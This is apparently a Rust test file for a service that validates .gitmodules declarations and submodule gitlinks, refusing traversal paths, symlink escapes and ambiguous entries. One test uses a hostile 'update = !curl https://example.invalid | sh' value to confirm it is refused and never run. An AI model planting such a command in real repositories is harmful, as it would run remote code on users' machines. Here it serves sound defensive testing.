use super::*;
use std::{
    path::Path,
    process::{Command, Stdio},
};

const PARENT: u128 = 10;
fn modules(entries: &[(&str, &str)]) -> String {
    entries
        .iter()
        .map(|(name, path)| {
            format!("[submodule \"{name}\"]\n\tpath = {path}\n\turl = git@example.invalid:org/{name}.git\n")
        })
        .collect()
}
fn facts<'a>(
    text: &'a str,
    blob: &'a str,
    links: &'a [(String, String)],
    conflicts: &'a [String],
) -> Facts<'a> {
    Facts {
        parent_project: Uuid::from_u128(1),
        parent_repository: Uuid::from_u128(PARENT),
        parent_commit: "a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1",
        gitlinks: links
            .iter()
            .map(|(p, o)| (p.as_str(), o.as_str(), blob))
            .collect(),
        modules: Some((blob, text)),
        path_conflicts: conflicts,
    }
}
fn cause(text: &str, links: &[(String, String)], conflicts: &[String]) -> Cause {
    let blob = blob_oid(text.as_bytes());
    declared(&facts(text, &blob, links, conflicts))
        .unwrap_err()
        .cause
}
fn link(path: &str, n: u8) -> (String, String) {
    (path.into(), format!("{:02x}", n + 1).repeat(20))
}

#[test]
fn blob_identity_matches_git_and_declaration_identity_tracks_reviewed_fields() {
    // `printf 'hello\n' | git hash-object --stdin`
    assert_eq!(
        blob_oid(b"hello\n"),
        "ce013625030ba8dba906f756967f9e9ca394464a"
    );
    let a = parse(&modules(&[("shared", "deps/shared")])).unwrap();
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].path, "deps/shared");
    assert_eq!(a[0].keys["url"], "git@example.invalid:org/shared.git");
    let same = parse("# comment\n[submodule \"shared\"]\n  url = \"git@example.invalid:org/shared.git\"\n  PATH = deps/shared\n").unwrap();
    assert_eq!(a[0].identity(), same[0].identity());
    let moved = parse(
        "[submodule \"shared\"]\n\tpath = deps/shared\n\turl = https://elsewhere.invalid/x.git\n",
    )
    .unwrap();
    assert_ne!(a[0].identity(), moved[0].identity());
    let branch = parse(&format!(
        "{}\tbranch = main\n",
        modules(&[("shared", "deps/shared")])
    ))
    .unwrap();
    assert_ne!(a[0].identity(), branch[0].identity());
}

#[test]
fn ambiguous_or_uninterpretable_declarations_refuse() {
    for text in [
        "[submodule \"a\"]\n\tpath = x\n[submodule \"a\"]\n\tpath = y\n",
        "[submodule \"a\"]\n\tpath = x\n\tpath = y\n",
        "[submodule \"a\"]\n\turl = u\n",
        "[submodule \"a\"]\n\tpath = x\n\tactive\n",
        "[include]\n\tpath = other\n",
        "[submodule \"a\"]\n\tpath = x # trailing\n",
        "[submodule \"a\"]\n\tpath = \"x\\\"y\"\n",
        "\tpath = x\n",
        "[submodule a]\n\tpath = x\n",
    ] {
        assert!(parse(text).is_err(), "{text}");
    }
    assert!(parse(&"#".repeat(MAX_MODULES_BYTES + 1)).is_err());
}

#[test]
fn six_direct_children_resolve_in_path_order_with_their_own_gitlinks() {
    let names = ["a", "b", "c", "d", "e", "f"];
    let pairs: Vec<(String, String)> = names
        .iter()
        .map(|n| (n.to_string(), format!("deps/{n}")))
        .collect();
    let refs: Vec<(&str, &str)> = pairs
        .iter()
        .map(|(a, b)| (a.as_str(), b.as_str()))
        .collect();
    let text = modules(&refs);
    let links: Vec<_> = names
        .iter()
        .enumerate()
        .rev()
        .map(|(i, n)| link(&format!("deps/{n}"), i as u8))
        .collect();
    let blob = blob_oid(text.as_bytes());
    let out = declared(&facts(&text, &blob, &links, &[])).unwrap();
    assert_eq!(out.len(), 6);
    let identities: BTreeSet<_> = out.iter().map(|(d, _)| d.identity()).collect();
    assert_eq!(identities.len(), 6);
    for (i, (d, oid)) in out.iter().enumerate() {
        assert_eq!(d.path, format!("deps/{}", names[i]));
        assert_eq!(*oid, link(&d.path, i as u8).1);
    }
}

#[test]
fn layout_refusals_name_the_path_and_never_resolve_partially() {
    let one = modules(&[("shared", "deps/shared")]);
    let ok = [link("deps/shared", 0)];
    // Gitlink without declaration, declaration without gitlink.
    assert_eq!(cause(&modules(&[]), &ok, &[]), Cause::LayoutUnsupported);
    assert_eq!(cause(&one, &[], &[]), Cause::LayoutUnsupported);
    // Nesting and overlap between children.
    let nested = modules(&[("shared", "deps/shared"), ("inner", "deps/shared/inner")]);
    assert_eq!(
        cause(
            &nested,
            &[link("deps/shared", 0), link("deps/shared/inner", 1)],
            &[]
        ),
        Cause::LayoutUnsupported
    );
    // Traversal, .git components and absolute paths.
    for bad in [
        "../escape",
        "deps/../../x",
        ".git/modules",
        "/abs",
        "deps/.GIT",
    ] {
        let text = modules(&[("x", bad)]);
        assert_eq!(
            cause(&text, &[link(bad, 0)], &[]),
            Cause::LayoutUnsupported,
            "{bad}"
        );
    }
    // A symlink on the declared path would escape the parent worktree.
    assert_eq!(
        cause(&one, &ok, &["deps".to_string()]),
        Cause::LayoutUnsupported
    );
    // Repeated path in .gitmodules (ambiguous child).
    let repeated =
        "[submodule \"a\"]\n\tpath = deps/shared\n[submodule \"b\"]\n\tpath = deps/shared\n";
    assert_eq!(cause(repeated, &ok, &[]), Cause::LayoutUnsupported);
    // Repeated gitlink entry.
    assert_eq!(
        cause(&one, &[ok[0].clone(), ok[0].clone()], &[]),
        Cause::LayoutUnsupported
    );
    // Gitlinks without any committed .gitmodules.
    let blob = blob_oid(b"");
    let mut f = facts("", &blob, &ok, &[]);
    f.modules = None;
    let refused = declared(&f).unwrap_err();
    assert_eq!(refused.cause, Cause::LayoutUnsupported);
    assert_eq!(refused.path, "deps/shared");
    assert_eq!(refused.required_oid.as_deref(), Some(ok[0].1.as_str()));
    // Bytes that do not hash to the reported blob are never parsed.
    let wrong = "f".repeat(40);
    assert!(declared(&facts(&one, &wrong, &ok, &[])).is_err());
    // An ordinary parent has no children at all.
    let mut plain = facts("", &blob, &[], &[]);
    plain.modules = None;
    assert!(declared(&plain).unwrap().is_empty());
}

#[test]
fn update_commands_and_modes_are_metadata_refusals_and_never_run() {
    for update in [
        "!curl https://example.invalid | sh",
        "rebase",
        "merge",
        "none",
    ] {
        let text = format!(
            "{}\tupdate = {update}\n",
            modules(&[("shared", "deps/shared")])
        );
        assert_eq!(
            cause(&text, &[link("deps/shared", 0)], &[]),
            Cause::MetadataChanged,
            "{update}"
        );
    }
    let bang = format!(
        "{}\tupdate = !true\n",
        modules(&[("shared", "deps/shared")])
    );
    assert_eq!(
        cause(&bang, &[link("deps/shared", 0)], &[]),
        Cause::MetadataChanged
    );
    let checkout = format!(
        "{}\tupdate = checkout\n",
        modules(&[("shared", "deps/shared")])
    );
    let blob = blob_oid(checkout.as_bytes());
    assert!(declared(&facts(&checkout, &blob, &[link("deps/shared", 0)], &[])).is_ok());
}

#[test]
fn each_cause_has_a_distinct_code_service_and_actionable_refusal() {
    let causes = [
        Cause::Unregistered,
        Cause::Unauthorized,
        Cause::RevisionUnavailable,
        Cause::LayoutUnsupported,
        Cause::MetadataChanged,
    ];
    let codes: BTreeSet<_> = causes.iter().map(|c| c.code()).collect();
    assert_eq!(codes.len(), causes.len());
    let oid = "b".repeat(40);
    for c in causes {
        let blocked = Blocked::new(
            c,
            "deps/shared",
            Some(&oid),
            "project:p".into(),
            "Do the next thing.".into(),
        );
        let refusal = blocked.refusal();
        assert_eq!(refusal.code(), "submodule_source");
        let shown = refusal.shown(42);
        assert_eq!(shown["cause"], c.code());
        assert_eq!(shown["path"], "deps/shared");
        assert_eq!(shown["required_oid"], oid);
        assert_eq!(shown["recorded_at_ms"], 42);
        let message = shown["message"].as_str().unwrap();
        for part in [
            "deps/shared",
            oid.as_str(),
            "project:p",
            blocked.service,
            "Do the next thing.",
        ] {
            assert!(message.contains(part), "{message} lacks {part}");
        }
        // The stored refusal round-trips exactly, so an unchanged refusal is
        // not recorded again.
        let stored = serde_json::to_value(&refusal).unwrap();
        assert_eq!(
            serde_json::from_value::<OfferRefusal>(stored).unwrap(),
            refusal
        );
        assert!(!message.contains("git@") && !message.contains("https://"));
    }
    let services: BTreeSet<_> = [
        Cause::Unregistered,
        Cause::Unauthorized,
        Cause::RevisionUnavailable,
        Cause::LayoutUnsupported,
    ]
    .iter()
    .map(|c| Blocked::new(*c, "p", None, "s".into(), "a".into()).service)
    .collect();
    assert_eq!(services.len(), 4);
}

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_AUTHOR_NAME", "Fixture")
        .env("GIT_AUTHOR_EMAIL", "fixture@example.invalid")
        .env("GIT_COMMITTER_NAME", "Fixture")
        .env("GIT_COMMITTER_EMAIL", "fixture@example.invalid")
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8(out.stdout).unwrap().trim().into()
}

/// Parent P pins deps/shared at A while the child's main moves to B. The
/// facts read from the real tree resolve to A, and the server's own parse of
/// the committed `.gitmodules` agrees with Git's.
#[test]
fn disposable_parent_declares_and_pins_child_a_after_child_main_moves_to_b() {
    let temp = tempfile::tempdir().unwrap();
    let parent = temp.path().join("parent");
    let child = temp.path().join("child");
    for dir in [&parent, &child] {
        std::fs::create_dir(dir).unwrap();
        git(dir, &["init", "-q", "-b", "main"]);
    }
    std::fs::write(child.join("file"), b"A").unwrap();
    git(&child, &["add", "file"]);
    git(&child, &["commit", "-q", "-m", "A"]);
    let a = git(&child, &["rev-parse", "HEAD"]);
    let text = "[submodule \"shared\"]\n\tpath = deps/shared\n\turl = ../child\n";
    std::fs::write(parent.join(".gitmodules"), text).unwrap();
    git(&parent, &["add", ".gitmodules"]);
    git(
        &parent,
        &[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{a},deps/shared"),
        ],
    );
    git(&parent, &["commit", "-q", "-m", "parent pins A"]);
    std::fs::write(child.join("file"), b"B with different bytes").unwrap();
    git(&child, &["commit", "-q", "-am", "B"]);
    let b = git(&child, &["rev-parse", "HEAD"]);
    assert_ne!(a, b);

    let p = git(&parent, &["rev-parse", "HEAD"]);
    let blob = git(&parent, &["rev-parse", "HEAD:.gitmodules"]);
    let committed = git(&parent, &["cat-file", "blob", &blob]) + "\n";
    assert_eq!(blob_oid(committed.as_bytes()), blob);
    let tree = git(&parent, &["ls-tree", "-r", "HEAD"]);
    let gitlinks: Vec<(String, String)> = tree
        .lines()
        .filter(|l| l.starts_with("160000 commit "))
        .map(|l| {
            let (meta, path) = l.split_once('\t').unwrap();
            (path.to_owned(), meta.split(' ').nth(2).unwrap().to_owned())
        })
        .collect();
    assert_eq!(gitlinks, vec![("deps/shared".to_string(), a.clone())]);
    let facts = Facts {
        parent_project: Uuid::from_u128(1),
        parent_repository: Uuid::from_u128(PARENT),
        parent_commit: &p,
        gitlinks: gitlinks
            .iter()
            .map(|(path, oid)| (path.as_str(), oid.as_str(), blob.as_str()))
            .collect(),
        modules: Some((&blob, &committed)),
        path_conflicts: &[],
    };
    let out = declared(&facts).unwrap();
    assert_eq!(out.len(), 1);
    assert_eq!(out[0].1, a);
    assert_ne!(out[0].1, b);
    let listed = git(&parent, &["config", "-f", ".gitmodules", "--list"]);
    assert!(listed.contains("submodule.shared.path=deps/shared"));
    assert_eq!(out[0].0.name, "shared");
    assert_eq!(out[0].0.keys["url"], "../child");
}
